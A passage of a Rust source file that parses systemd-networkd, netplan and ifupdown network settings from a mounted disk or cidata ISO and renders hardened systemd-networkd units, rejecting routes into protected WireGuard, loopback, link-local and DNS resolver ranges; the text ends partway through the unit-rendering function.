//! Safely imports validated network settings from a read-only host disk or
//! `cidata` ISO into `systemd-networkd`, blocking unmeasured disk routes from
//! hijacking CGNAT WireGuard mesh (`100.64.0.0/10`), loopback/link-local, or
//! measured DoT resolver IPs, and enforcing `UseDNS=no`.

use std::collections::BTreeMap;
use std::fs;
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};
use std::path::{Path, PathBuf};

const VIRTUAL_PREFIXES: &[&str] = &[
    "wg", "wt", "docker", "br-", "veth", "virbr", "tun", "tap", "gre", "sit", "dummy",
];
const MAX_NETWORK_FILE_BYTES: usize = 256 * 1024;
const MAX_YAML_DEPTH: usize = 16;
const IGNORED_IFUPDOWN_KEYS: &[&str] = &[
    "pre-up",
    "up",
    "post-up",
    "pre-down",
    "down",
    "post-down",
];

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RouteSpec {
    pub gateway: String,
    pub destination: Option<String>,
    pub on_link: bool,
}

#[derive(Debug, Clone, Default)]
pub struct InterfaceConfig {
    pub name: String,
    pub mac: Option<String>,
    pub dhcp4: bool,
    pub dhcp6: bool,
    pub accept_ra: Option<bool>,
    pub addresses: Vec<String>,
    pub gateways: Vec<(String, bool)>,
    pub routes: Vec<RouteSpec>,
    pub mtu: Option<u16>,
}

impl InterfaceConfig {
    fn new(name: impl Into<String>) -> Self {
        Self {
            name: name.into(),
            ..Default::default()
        }
    }

    fn merge_from(&mut self, other: InterfaceConfig) {
        if self.mac.is_none() && other.mac.is_some() {
            self.mac = other.mac;
        }
        self.dhcp4 |= other.dhcp4;
        self.dhcp6 |= other.dhcp6;
        if let Some(ra) = other.accept_ra {
            self.accept_ra = Some(self.accept_ra.map_or(ra, |cur| cur || ra));
        }
        for addr in other.addresses {
            if !self.addresses.contains(&addr) {
                self.addresses.push(addr);
            }
        }
        for (gw, on_link) in other.gateways {
            add_gateway(self, &gw, on_link);
        }
        for route in other.routes {
            if !self.routes.contains(&route) {
                self.routes.push(route);
            }
        }
        if other.mtu.is_some() {
            self.mtu = other.mtu;
        }
    }

    fn has_content(&self) -> bool {
        self.dhcp4
            || self.dhcp6
            || self.accept_ra == Some(true)
            || !self.addresses.is_empty()
            || !self.gateways.is_empty()
            || !self.routes.is_empty()
            || self.mtu.is_some()
    }
}

fn is_valid_iface_name(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 15
        && name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b':' | b'-'))
}

fn is_ignored_iface(name: &str) -> bool {
    let clean = name.trim();
    if clean.is_empty() || clean == "lo" || !is_valid_iface_name(clean) {
        return true;
    }
    VIRTUAL_PREFIXES.iter().any(|p| clean.starts_with(p))
}

fn safe_read_text(path: &Path) -> Option<String> {
    use std::io::Read;
    let meta = fs::symlink_metadata(path).ok()?;
    if meta.file_type().is_symlink() || !meta.is_file() {
        return None;
    }
    let mut opts = fs::OpenOptions::new();
    opts.read(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        opts.custom_flags(libc::O_NOFOLLOW);
    }
    let file = opts.open(path).ok()?;
    if !file.metadata().ok()?.is_file() {
        return None;
    }
    let mut bytes = Vec::new();
    file.take((MAX_NETWORK_FILE_BYTES + 1) as u64)
        .read_to_end(&mut bytes)
        .ok()?;
    if bytes.len() > MAX_NETWORK_FILE_BYTES {
        return None;
    }
    Some(String::from_utf8_lossy(&bytes).into_owned())
}

fn list_safe_files(dir: &Path, suffixes: Option<&[&str]>) -> Vec<PathBuf> {
    let Ok(meta) = fs::symlink_metadata(dir) else {
        return Vec::new();
    };
    if meta.file_type().is_symlink() || !meta.is_dir() {
        return Vec::new();
    }
    let Ok(rd) = fs::read_dir(dir) else {
        return Vec::new();
    };
    let mut entries: Vec<(String, PathBuf)> = rd
        .filter_map(|e| e.ok())
        .filter_map(|e| {
            let name = e.file_name().into_string().ok()?;
            Some((name, e.path()))
        })
        .collect();
    entries.sort_by(|a, b| a.0.cmp(&b.0));

    let mut out = Vec::new();
    for (name, full) in entries {
        if name.starts_with('.') {
            continue;
        }
        let Ok(m) = fs::symlink_metadata(&full) else {
            continue;
        };
        if m.file_type().is_symlink() || !m.is_file() {
            continue;
        }
        if let Some(sufs) = suffixes
            && !sufs.iter().any(|s| name.ends_with(s))
        {
            continue;
        }
        out.push(full);
    }
    out
}

fn validate_ip(raw: &str) -> Option<IpAddr> {
    raw.trim().parse::<IpAddr>().ok()
}

fn parse_cidr(raw: &str) -> Option<(IpAddr, u8)> {
    let (ip_part, pfx_part) = raw.trim().split_once('/')?;
    let ip: IpAddr = ip_part.trim().parse().ok()?;
    let pfx: u8 = pfx_part.trim().parse().ok()?;
    let max_pfx = match ip {
        IpAddr::V4(_) => 32,
        IpAddr::V6(_) => 128,
    };
    if pfx > max_pfx {
        return None;
    }
    Some((ip, pfx))
}

fn netmask_to_prefix(mask_str: &str) -> Option<u8> {
    let trimmed = mask_str.trim();
    if let Ok(ip4) = trimmed.parse::<Ipv4Addr>() {
        let bits = u32::from(ip4);
        let ones = bits.leading_ones() as u8;
        let expected = if ones == 0 {
            0
        } else {
            !0u32 << (32 - ones)
        };
        if bits == expected {
            return Some(ones);
        }
        return None;
    }
    let p: u8 = trimmed.parse().ok()?;
    if p <= 128 { Some(p) } else { None }
}

fn validate_cidr(value: &str, netmask: Option<&str>) -> Option<String> {
    let raw = value.trim();
    if raw.is_empty() {
        return None;
    }
    if let Some((ip, pfx)) = parse_cidr(raw) {
        return Some(format!("{ip}/{pfx}"));
    }
    let ip: IpAddr = raw.parse().ok()?;
    let pfx = match netmask.and_then(netmask_to_prefix) {
        Some(p) => {
            let max_p = match ip {
                IpAddr::V4(_) => 32,
                IpAddr::V6(_) => 128,
            };
            if p <= max_p { p } else { return None }
        }
        None => match ip {
            IpAddr::V4(_) => 24,
            IpAddr::V6(_) => 64,
        },
    };
    Some(format!("{ip}/{pfx}"))
}

fn validate_interface_address_cidr(value: &str, netmask: Option<&str>) -> Option<String> {
    let cidr = validate_cidr(value, netmask)?;
    let (ip, pfx) = parse_cidr(&cidr)?;
    // Reject /0, unspecified, loopback, multicast, or any interface address overlapping
    // protected ranges (CGNAT 100.64.0.0/10 WireGuard mesh, loopback, link-local, or DoT
    // resolvers) so an unauthenticated ELKMTA01/disk unit cannot hijack wg-mesh traffic onto eth0.
    if pfx == 0
        || ip.is_unspecified()
        || ip.is_loopback()
        || ip.is_multicast()
        || is_protected_route(ip, pfx)
    {
        return None;
    }
    Some(cidr)
}

fn mask_ipv4(ip: Ipv4Addr, prefix: u8) -> u32 {
    if prefix == 0 {
        0
    } else {
        u32::from(ip) & (!0u32 << (32 - prefix))
    }
}

fn mask_ipv6(ip: Ipv6Addr, prefix: u8) -> u128 {
    if prefix == 0 {
        0
    } else {
        u128::from(ip) & (!0u128 << (128 - prefix))
    }
}

fn format_canonical_network(ip: IpAddr, prefix: u8) -> String {
    match ip {
        IpAddr::V4(v4) => format!("{}/{}", Ipv4Addr::from(mask_ipv4(v4, prefix)), prefix),
        IpAddr::V6(v6) => format!("{}/{}", Ipv6Addr::from(mask_ipv6(v6, prefix)), prefix),
    }
}

fn nets_overlap(a: (IpAddr, u8), b: (IpAddr, u8)) -> bool {
    match (a, b) {
        ((IpAddr::V4(ip1), p1), (IpAddr::V4(ip2), p2)) => {
            let p = p1.min(p2);
            mask_ipv4(ip1, p) == mask_ipv4(ip2, p)
        }
        ((IpAddr::V6(ip1), p1), (IpAddr::V6(ip2), p2)) => {
            let p = p1.min(p2);
            mask_ipv6(ip1, p) == mask_ipv6(ip2, p)
        }
        _ => false,
    }
}

fn is_protected_route(ip: IpAddr, prefix: u8) -> bool {
    if prefix == 0 {
        return false;
    }
    const PROTECTED_V4: &[(Ipv4Addr, u8)] = &[
        (Ipv4Addr::new(100, 64, 0, 0), 10),
        (Ipv4Addr::new(127, 0, 0, 0), 8),
        (Ipv4Addr::new(169, 254, 0, 0), 16),
        (Ipv4Addr::new(9, 9, 9, 9), 32),
        (Ipv4Addr::new(149, 112, 112, 112), 32),
        (Ipv4Addr::new(194, 242, 2, 2), 32),
    ];
    const PROTECTED_V6: &[(&str, u8)] = &[
        ("::1", 128),
        ("fe80::", 10),
        ("2620:fe::fe", 128),
        ("2620:fe::9", 128),
        ("2a07:e340::2", 128),
    ];
    match ip {
        IpAddr::V4(_) => PROTECTED_V4
            .iter()
            .any(|&(p_ip, p_len)| nets_overlap((ip, prefix), (IpAddr::V4(p_ip), p_len))),
        IpAddr::V6(_) => PROTECTED_V6.iter().any(|&(p_str, p_len)| {
            p_str
                .parse::<Ipv6Addr>()
                .is_ok_and(|p_ip| nets_overlap((ip, prefix), (IpAddr::V6(p_ip), p_len)))
        }),
    }
}

fn validate_mtu(raw: &str) -> Option<u16> {
    let mtu: u16 = raw.trim().parse().ok()?;
    if (576..=9000).contains(&mtu) {
        Some(mtu)
    } else {
        None
    }
}

fn validate_mac(raw: &str) -> Option<String> {
    let s = raw.trim();
    let parts: Vec<&str> = s.split(':').collect();
    if parts.len() != 6
        || !parts
            .iter()
            .all(|p| p.len() == 2 && p.bytes().all(|b| b.is_ascii_hexdigit()))
    {
        return None;
    }
    Some(s.to_ascii_lowercase())
}

fn parse_bool(raw: &str) -> Option<bool> {
    match raw.trim().to_ascii_lowercase().as_str() {
        "yes" | "true" | "on" | "1" => Some(true),
        "no" | "false" | "off" | "0" => Some(false),
        _ => None,
    }
}

fn is_disallowed_gateway_ip(ip: IpAddr) -> bool {
    ip.is_loopback()
        || ip.is_unspecified()
        || ip.is_multicast()
        || matches!(ip, IpAddr::V4(v4) if (u32::from(v4) & 0xFFC0_0000) == 0x6440_0000)
}

fn add_gateway(cfg: &mut InterfaceConfig, gw: &str, on_link: bool) {
    let Some(ip) = validate_ip(gw) else {
        return;
    };
    if is_disallowed_gateway_ip(ip) {
        return;
    }
    let ip_str = ip.to_string();
    for (existing, existing_onlink) in &mut cfg.gateways {
        if *existing == ip_str {
            if on_link && !*existing_onlink {
                *existing_onlink = true;
            }
            return;
        }
    }
    cfg.gateways.push((ip_str, on_link));
}

fn add_route(cfg: &mut InterfaceConfig, dest: Option<&str>, gw: &str, on_link: bool) {
    let Some(gw_ip) = validate_ip(gw) else {
        return;
    };
    if is_disallowed_gateway_ip(gw_ip) {
        return;
    }
    let gw_str = gw_ip.to_string();
    let Some(d) = dest else {
        add_gateway(cfg, &gw_str, on_link);
        return;
    };
    let low = d.trim().to_ascii_lowercase();
    if low == "default" || low == "0.0.0.0/0" || low == "::/0" {
        add_gateway(cfg, &gw_str, on_link);
        return;
    }
    let Some((ip, pfx)) = parse_cidr(d) else {
        return;
    };
    if pfx == 0 {
        add_gateway(cfg, &gw_str, on_link);
        return;
    }
    if is_protected_route(ip, pfx) {
        return;
    }
    let route = RouteSpec {
        gateway: gw_str,
        destination: Some(format_canonical_network(ip, pfx)),
        on_link,
    };
    if !cfg.routes.contains(&route) {
        cfg.routes.push(route);
    }
}

fn parse_systemd_network_unit_text(stem: &str, text: &str) -> Option<InterfaceConfig> {
    let mut match_names = Vec::new();
    let mut match_mac = None;
    let mut section = String::new();
    let mut cfg = InterfaceConfig::new("");
    let mut route_gw: Option<String> = None;
    let mut route_dest: Option<String> = None;
    let mut route_onlink = false;

    let flush_route = |cfg: &mut InterfaceConfig,
                       gw: &mut Option<String>,
                       dest: &mut Option<String>,
                       on_link: &mut bool| {
        if let Some(g) = gw.take() {
            add_route(cfg, dest.as_deref(), &g, *on_link);
        }
        *dest = None;
        *on_link = false;
    };

    for raw_line in text.lines() {
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        if line.starts_with('[') && line.ends_with(']') {
            if section == "Route" {
                flush_route(&mut cfg, &mut route_gw, &mut route_dest, &mut route_onlink);
            }
            section = line[1..line.len() - 1].trim().to_string();
            continue;
        }
        let Some((k, v)) = line.split_once('=') else {
            continue;
        };
        let key = k.trim();
        let val = v.trim();
        match section.as_str() {
            "Match" => {
                if key == "Name" {
                    match_names.extend(val.split_whitespace().map(String::from));
                } else if key == "MACAddress"
                    && let Some(m) = validate_mac(val)
                {
                    match_mac = Some(m);
                }
            }
            "Network" => match key {
                "DHCP" => match val.to_ascii_lowercase().as_str() {
                    "yes" => {
                        cfg.dhcp4 = true;
                        cfg.dhcp6 = true;
                    }
                    "ipv4" => cfg.dhcp4 = true,
                    "ipv6" => cfg.dhcp6 = true,
                    _ => {}
                },
                "IPv6AcceptRA" => {
                    if let Some(b) = parse_bool(val) {
                        cfg.accept_ra = Some(b);
                    }
                }
                "Address" => {
                    if let Some(c) = validate_interface_address_cidr(val, None)
                        && !cfg.addresses.contains(&c)
                    {
                        cfg.addresses.push(c);
                    }
                }
                "Gateway" => add_gateway(&mut cfg, val, false),
                "MTUBytes" => {
                    if let Some(m) = validate_mtu(val) {
                        cfg.mtu = Some(m);
                    }
                }
                _ => {}
            },
            "Address" if key == "Address" => {
                if let Some(c) = validate_interface_address_cidr(val, None)
                    && !cfg.addresses.contains(&c)
                {
                    cfg.addresses.push(c);
                }
            }
            "Route" => match key {
                "Gateway" => route_gw = Some(val.to_string()),
                "Destination" => route_dest = Some(val.to_string()),
                "GatewayOnLink" => route_onlink = parse_bool(val) == Some(true),
                _ => {}
            },
            _ => {}
        }
    }
    if section == "Route" {
        flush_route(&mut cfg, &mut route_gw, &mut route_dest, &mut route_onlink);
    }

    // Reject units that attempt to match loopback, wildcard-all, or virtual/WireGuard interfaces.
    if match_names.iter().any(|n| {
        n == "lo"
            || n == "*"
            || n.starts_with('*')
            || n.starts_with('?')
            || VIRTUAL_PREFIXES.iter().any(|p| n.starts_with(p))
    }) {
        return None;
    }

    let iface_name = match match_names.iter().find(|n| !is_ignored_iface(n)) {
        Some(n) => n.clone(),
        None => {
            if match_names
                .iter()
                .any(|n| matches!(n.as_str(), "eth*" | "en*"))
            {
                "eth0".to_string()
            } else {
                let cleaned: String = stem
                    .chars()
                    .filter(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | ':' | '-'))
                    .take(15)
                    .collect();
                if cleaned.is_empty() || is_ignored_iface(&cleaned) {
                    "eth0".to_string()
                } else {
                    cleaned
                }
            }
        }
    };
    cfg.name = iface_name;
    cfg.mac = match_mac;
    if cfg.has_content() {
        Some(cfg)
    } else {
        None
    }
}

fn parse_systemd_network_files(mount_dir: &Path) -> Vec<InterfaceConfig> {
    let net_dir = mount_dir.join("etc/systemd/network");
    let files = list_safe_files(&net_dir, Some(&[".network"]));
    let mut configs = Vec::new();

    for path in files {
        let Some(text) = safe_read_text(&path) else {
            continue;
        };
        let stem = path
            .file_stem()
            .and_then(|s| s.to_str())
            .unwrap_or("eth0");
        if let Some(cfg) = parse_systemd_network_unit_text(stem, &text) {
            configs.push(cfg);
        }
    }
    configs
}

// Minimal indentation-aware YAML subset parser for netplan / cloud-init `network-config`.
#[derive(Debug, Clone)]
enum YamlVal {
    Scalar(String),
    List(Vec<YamlVal>),
    Map(BTreeMap<String, YamlVal>),
}

impl YamlVal {
    fn as_map(&self) -> Option<&BTreeMap<String, YamlVal>> {
        match self {
            YamlVal::Map(m) => Some(m),
            _ => None,
        }
    }
    fn as_list(&self) -> Option<&[YamlVal]> {
        match self {
            YamlVal::List(l) => Some(l),
            _ => None,
        }
    }
    fn as_str(&self) -> Option<&str> {
        match self {
            YamlVal::Scalar(s) => Some(s.as_str()),
            _ => None,
        }
    }
}

fn strip_yaml_comment(line: &str) -> String {
    let mut in_quote: Option<char> = None;
    let mut out = String::with_capacity(line.len());
    for ch in line.chars() {
        if ch == '"' || ch == '\'' {
            if in_quote == Some(ch) {
                in_quote = None;
            } else if in_quote.is_none() {
                in_quote = Some(ch);
            }
        } else if ch == '#' && in_quote.is_none() {
            break;
        }
        out.push(ch);
    }
    out.trim_end().to_string()
}

fn unquote_scalar(raw: &str) -> String {
    let val = raw.trim();
    if val.len() >= 2
        && ((val.starts_with('"') && val.ends_with('"'))
            || (val.starts_with('\'') && val.ends_with('\'')))
    {
        return val[1..val.len() - 1].to_string();
    }
    val.to_string()
}

fn split_yaml_kv(text: &str) -> Option<(String, String)> {
    let mut in_quote: Option<char> = None;
    let chars: Vec<(usize, char)> = text.char_indices().collect();
    for (pos, (idx, ch)) in chars.iter().enumerate() {
        if *ch == '"' || *ch == '\'' {
            if in_quote == Some(*ch) {
                in_quote = None;
            } else if in_quote.is_none() {
                in_quote = Some(*ch);
            }
        } else if *ch == ':' && in_quote.is_none() {
            let next_ok = match chars.get(pos + 1) {
                None => true,
                Some((_, next_ch)) => next_ch.is_whitespace(),
            };
            if next_ok {
                let k = unquote_scalar(&text[..*idx]);
                let v = text[idx + 1..].trim().to_string();
                return Some((k, v));
            }
        }
    }
    None
}

fn parse_yaml_block(
    lines: &[(usize, String)],
    mut idx: usize,
    min_indent: usize,
    depth: usize,
) -> (YamlVal, usize) {
    if idx >= lines.len() || depth >= MAX_YAML_DEPTH {
        return (YamlVal::Map(BTreeMap::new()), idx);
    }
    if lines[idx].1.starts_with("- ") {
        let mut items = Vec::new();
        let list_indent = lines[idx].0;
        while idx < lines.len() && lines[idx].0 == list_indent && lines[idx].1.starts_with("- ") {
            let rest = lines[idx].1[2..].trim().to_string();
            idx += 1;
            if let Some((k, val)) = split_yaml_kv(&rest) {
                let mut obj = BTreeMap::new();
                if !val.is_empty() {
                    obj.insert(k, YamlVal::Scalar(unquote_scalar(&val)));
                } else {
                    obj.insert(k, YamlVal::Map(BTreeMap::new()));
                }
                while idx < lines.len() && lines[idx].0 > list_indent {
                    if let Some((sk, sv)) = split_yaml_kv(&lines[idx].1) {
                        if !sv.is_empty() {
                            obj.insert(sk, YamlVal::Scalar(unquote_scalar(&sv)));
                        } else {
                            obj.insert(sk, YamlVal::Map(BTreeMap::new()));
                        }
                    }
                    idx += 1;
                }
                items.push(YamlVal::Map(obj));
            } else {
                items.push(YamlVal::Scalar(unquote_scalar(&rest)));
            }
        }
        return (YamlVal::List(items), idx);
    }

    let mut mapping = BTreeMap::new();
    while idx < lines.len() && lines[idx].0 >= min_indent {
        let (indent, ref content) = lines[idx];
        if indent > min_indent || content.starts_with("- ") {
            break;
        }
        let Some((key, val)) = split_yaml_kv(content) else {
            break;
        };
        idx += 1;
        if val.starts_with('[') && val.ends_with(']') {
            let inner = val[1..val.len() - 1].trim();
            let list = if inner.is_empty() {
                Vec::new()
            } else {
                inner
                    .split(',')
                    .map(|p| p.trim())
                    .filter(|p| !p.is_empty())
                    .map(|p| YamlVal::Scalar(unquote_scalar(p)))
                    .collect()
            };
            mapping.insert(key, YamlVal::List(list));
        } else if !val.is_empty() {
            mapping.insert(key, YamlVal::Scalar(unquote_scalar(&val)));
        } else if idx < lines.len()
            && (lines[idx].0 > indent
                || (lines[idx].0 == indent && lines[idx].1.starts_with("- ")))
        {
            let (child, next_idx) = parse_yaml_block(lines, idx, lines[idx].0, depth + 1);
            mapping.insert(key, child);
            idx = next_idx;
        } else {
            mapping.insert(key, YamlVal::Map(BTreeMap::new()));
        }
    }
    (YamlVal::Map(mapping), idx)
}

fn parse_yaml_map(text: &str) -> BTreeMap<String, YamlVal> {
    let mut lines = Vec::new();
    for raw in text.lines() {
        let cleaned = strip_yaml_comment(raw);
        let trimmed = cleaned.trim();
        if trimmed.is_empty() {
            continue;
        }
        let indent = cleaned.len() - cleaned.trim_start_matches(' ').len();
        lines.push((indent, trimmed.to_string()));
    }
    if lines.is_empty() {
        return BTreeMap::new();
    }
    let (val, _) = parse_yaml_block(&lines, 0, lines[0].0, 0);
    match val {
        YamlVal::Map(m) => m,
        _ => BTreeMap::new(),
    }
}

fn parse_netplan_files(mount_dir: &Path) -> Vec<InterfaceConfig> {
    let mut files = list_safe_files(&mount_dir.join("etc/netplan"), Some(&[".yaml", ".yml"]));
    let cidata_netcfg = mount_dir.join("network-config");
    if let Ok(m) = fs::symlink_metadata(&cidata_netcfg)
        && !m.file_type().is_symlink()
        && m.is_file()
    {
        files.push(cidata_netcfg);
    }

    let mut merged: BTreeMap<String, InterfaceConfig> = BTreeMap::new();
    for path in files {
        let Some(text) = safe_read_text(&path) else {
            continue;
        };
        let doc = parse_yaml_map(&text);
        let ethernets = doc
            .get("network")
            .and_then(YamlVal::as_map)
            .and_then(|n| n.get("ethernets"))
            .or_else(|| doc.get("ethernets"))
            .and_then(YamlVal::as_map);
        let Some(ethernets) = ethernets else {
            continue;
        };

        for (raw_iface, spec_val) in ethernets {
            let iface = raw_iface.trim();
            if is_ignored_iface(iface) {
                continue;
            }
            let Some(spec) = spec_val.as_map() else {
                continue;
            };
            let mut cfg = InterfaceConfig::new(iface);
            if let Some(m) = spec
                .get("match")
                .and_then(YamlVal::as_map)
                .and_then(|mm| mm.get("macaddress"))
                .and_then(YamlVal::as_str)
                .and_then(validate_mac)
            {
                cfg.mac = Some(m);
            }
            if spec.get("dhcp4").and_then(YamlVal::as_str).and_then(parse_bool) == Some(true) {
                cfg.dhcp4 = true;
            }
            if spec.get("dhcp6").and_then(YamlVal::as_str).and_then(parse_bool) == Some(true) {
                cfg.dhcp6 = true;
            }
            if let Some(ara) = spec
                .get("accept-ra")
                .and_then(YamlVal::as_str)
                .and_then(parse_bool)
            {
                cfg.accept_ra = Some(ara);
            }
            if let Some(mtu) = spec.get("mtu").and_then(YamlVal::as_str).and_then(validate_mtu) {
                cfg.mtu = Some(mtu);
            }
            if let Some(addrs) = spec.get("addresses").and_then(YamlVal::as_list) {
                for item in addrs {
                    if let Some(s) = item.as_str()
                        && let Some(cidr) = validate_interface_address_cidr(s, None)
                        && !cfg.addresses.contains(&cidr)
                    {
                        cfg.addresses.push(cidr);
                    }
                }
            }
            for gw_key in ["gateway4", "gateway6"] {
                if let Some(gw) = spec.get(gw_key).and_then(YamlVal::as_str) {
                    add_gateway(&mut cfg, gw, false);
                }
            }
            if let Some(routes) = spec.get("routes").and_then(YamlVal::as_list) {
                for r in routes {
                    if let Some(rmap) = r.as_map()
                        && let Some(via) = rmap.get("via").and_then(YamlVal::as_str)
                    {
                        let to = rmap.get("to").and_then(YamlVal::as_str);
                        let on_link = rmap
                            .get("on-link")
                            .and_then(YamlVal::as_str)
                            .and_then(parse_bool)
                            == Some(true);
                        add_route(&mut cfg, to, via, on_link);
                    }
                }
            }
            if cfg.has_content() {
                if let Some(existing) = merged.get_mut(iface) {
                    existing.merge_from(cfg);
                } else {
                    merged.insert(iface.to_string(), cfg);
                }
            }
        }
    }
    merged.into_values().collect()
}

fn unwrap_ifupdown_lines(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut buf = String::new();
    for raw in text.lines() {
        let no_comment = raw.split('#').next().unwrap_or("").trim_end();
        if no_comment.trim().is_empty() {
            if !buf.is_empty() {
                out.push(std::mem::take(&mut buf));
            }
            continue;
        }
        if let Some(stripped) = no_comment.strip_suffix('\\') {
            buf.push_str(stripped);
            buf.push(' ');
        } else {
            buf.push_str(no_comment);
            out.push(std::mem::take(&mut buf));
        }
    }
    if !buf.is_empty() {
        out.push(buf);
    }
    out
}

fn parse_interfaces_files(mount_dir: &Path) -> Vec<InterfaceConfig> {
    let mut paths = Vec::new();
    let main_file = mount_dir.join("etc/network/interfaces");
    if let Ok(m) = fs::symlink_metadata(&main_file)
        && !m.file_type().is_symlink()
        && m.is_file()
    {
        paths.push(main_file);
    }
    for p in list_safe_files(&mount_dir.join("etc/network/interfaces.d"), None) {
        if !p
            .file_name()
            .and_then(|n| n.to_str())
            .is_some_and(|n| n.contains(".dpkg-"))
        {
            paths.push(p);
        }
    }

    let mut merged: BTreeMap<String, InterfaceConfig> = BTreeMap::new();
    for path in paths {
        let Some(text) = safe_read_text(&path) else {
            continue;
        };
        let mut cur_iface: Option<String> = None;
        let mut cur_family = String::new();
        let mut cur_method = String::new();
        let mut cur_attrs: Vec<(String, String)> = Vec::new();

        let flush = |merged: &mut BTreeMap<String, InterfaceConfig>,
                     iface_opt: &mut Option<String>,
                     family: &str,
                     method: &str,
                     attrs: &mut Vec<(String, String)>| {
            let Some(iface) = iface_opt.take() else {
                attrs.clear();
                return;
            };
            if is_ignored_iface(&iface) {
                attrs.clear();
                return;
            }
            let mut cfg = InterfaceConfig::new(&iface);
            let mut map: BTreeMap<String, Vec<String>> = BTreeMap::new();
            for (k, v) in attrs.drain(..) {
                map.entry(k).or_default().push(v);
            }
            match method {
                "dhcp" => {
                    if family == "inet" {
                        cfg.dhcp4 = true;
                    } else if family == "inet6" {
                        cfg.dhcp6 = true;
                    }
                }
                "auto" if family == "inet6" => cfg.accept_ra = Some(true),
                "static" => {
                    let netmask = map.get("netmask").and_then(|v| v.last()).map(String::as_str);
                    if let Some(addrs) = map.get("address") {
                        for a in addrs {
                            if let Some(cidr) = validate_interface_address_cidr(a, netmask)
                                && !cfg.addresses.contains(&cidr)
                            {
                                cfg.addresses.push(cidr);
                            }
                        }
                    }
                    if let Some(ptps) = map.get("pointopoint") {
                        for p in ptps {
                            add_gateway(&mut cfg, p, true);
                        }
                    }
                    if let Some(gws) = map.get("gateway") {
                        for g in gws {
                            add_gateway(&mut cfg, g, false);
                        }
                    }
                    if let Some(mtu) = map
                        .get("mtu")
                        .and_then(|v| v.last())
                        .and_then(|s| validate_mtu(s))
                    {
                        cfg.mtu = Some(mtu);
                    }
                    if let Some(hw) = map.get("hwaddress").and_then(|v| v.last())
                        && let Some(last_tok) = hw.split_whitespace().last()
                        && let Some(m) = validate_mac(last_tok)
                    {
                        cfg.mac = Some(m);
                    }
                }
                _ => {}
            }
            if cfg.has_content() {
                if let Some(existing) = merged.get_mut(&iface) {
                    existing.merge_from(cfg);
                } else {
                    merged.insert(iface, cfg);
                }
            }
        };

        for line in unwrap_ifupdown_lines(&text) {
            let tokens: Vec<&str> = line.split_whitespace().collect();
            if tokens.is_empty() {
                continue;
            }
            let kw = tokens[0].to_ascii_lowercase();
            if matches!(
                kw.as_str(),
                "auto" | "allow-hotplug" | "allow-auto" | "mapping" | "source" | "source-directory"
            ) {
                flush(&mut merged, &mut cur_iface, &cur_family, &cur_method, &mut cur_attrs);
                continue;
            }
            if kw == "iface" && tokens.len() >= 4 {
                flush(&mut merged, &mut cur_iface, &cur_family, &cur_method, &mut cur_attrs);
                cur_iface = Some(tokens[1].to_string());
                cur_family = tokens[2].to_ascii_lowercase();
                cur_method = tokens[3].to_ascii_lowercase();
                continue;
            }
            if cur_iface.is_some() && !IGNORED_IFUPDOWN_KEYS.contains(&kw.as_str()) {
                cur_attrs.push((kw, tokens[1..].join(" ")));
            }
        }
        flush(&mut merged, &mut cur_iface, &cur_family, &cur_method, &mut cur_attrs);
    }
    merged.into_values().collect()
}

pub fn import_network_configs(mount_dir: &Path) -> Vec<InterfaceConfig> {
    let s = parse_systemd_network_files(mount_dir);
    if !s.is_empty() {
        return s;
    }
    let n = parse_netplan_files(mount_dir);
    if !n.is_empty() {
        return n;
    }
    parse_interfaces_files(mount_dir)
}

fn gateway_needs_onlink(gw_str: &str, addresses: &[String], on_link_hint: bool) -> bool {
    if on_link_hint {
        return true;
    }
    let Ok(gw_ip) = gw_str.parse::<IpAddr>() else {
        return true;
    };
    let mut same_family = Vec::new();
    for addr in addresses {
        if let Some((ip, pfx)) = parse_cidr(addr)
            && matches!(
                (ip, gw_ip),
                (IpAddr::V4(_), IpAddr::V4(_)) | (IpAddr::V6(_), IpAddr::V6(_))
            )
        {
            same_family.push((ip, pfx));
        }
    }
    if same_family.is_empty() {
        return true;
    }
    let gw_host_pfx = match gw_ip {
        IpAddr::V4(_) => 32,
        IpAddr::V6(_) => 128,
    };
    !same_family
        .iter()
        .any(|&(net_ip, pfx)| nets_overlap((net_ip, pfx), (gw_ip, gw_host_pfx)))
}

pub fn render_network_unit(cfg: &InterfaceConfig, single_iface: bool) -> String {
    let mut lines = vec!["[Match]".to_string()];
    if single_iface {
        lines.push("Name=eth* en*".to_string());
    } else if let Some(ref mac) = cfg.mac {
        lines.push(format!("MACAddress={mac}"));
    } else {
        lines.push(format!("Name={}", cfg.name));
    }

    lines.push(String::new());
    lines.push("[Network]".to_string());
    if cfg.dhcp4 && cfg.dhcp6 {
        lines.push("DHCP=yes".to_string());
    } else if cfg.dhcp4 {
        lines.push("DHCP=ipv4".to_string());
    } else if cfg.dhcp6 {
        lines.push("DHCP=ipv6".to_string());
    } else if !cfg.addresses.is_empty() {
        lines.push("DHCP=no".to_string());
    }

    let has_v6_addr = cfg
        .addresses
        .iter()
        .any(|a| parse_cidr(a).is_some_and(|(ip, _)| matches!(ip, IpAddr::V6(_))));
    if cfg.accept_ra == Some(true) {
        lines.push("IPv6AcceptRA=yes".to_string());
    } else if cfg.accept_ra == Some(false) || (!cfg.dhcp6 && has_v6_addr) {
        lines.push("IPv6AcceptRA=no".to_string());
    }

    if let Some(mtu) = cfg.mtu {
        lines.push(format!("MTUBytes={mtu}"));
    }

    lines.extend([
        String::new(),
        "[DHCPv4]".to_string(),
        "UseDNS=no".to_string(),
        "UseRoutes=no".to_string(),
        "UseGateway=yes".to_string(),
        "UseHostname=no".to_string(),
        "UseNTP=no".to_string(),
        "UseDomains=no".to_string(),
        String::new(),
        "[DHCPv6]".to_string(),
        "UseDNS=no".to_string(),
        "UseHostname=no".to_string(),
        "UseNTP=no".to_string(),
        "UseDomains=no".to_string(),
        String::new(),
        "[IPv6AcceptRA]".to_string(),
        "UseDNS=no".to_string(),
        "UseDomains=no".to_string(),
        "UseRoutePrefix=no".to_string(),
    ]);

    for addr in &cfg.addresses {
        lines.push(String::new());
        lines.push("[Address]".to_string());
        lines.push(format!("Address={addr}"));
    }

    for (gw_ip, on_link_hint) in &cfg.gateways {
        lines.push(String::new());
        lines.push("[Route]".to_string());
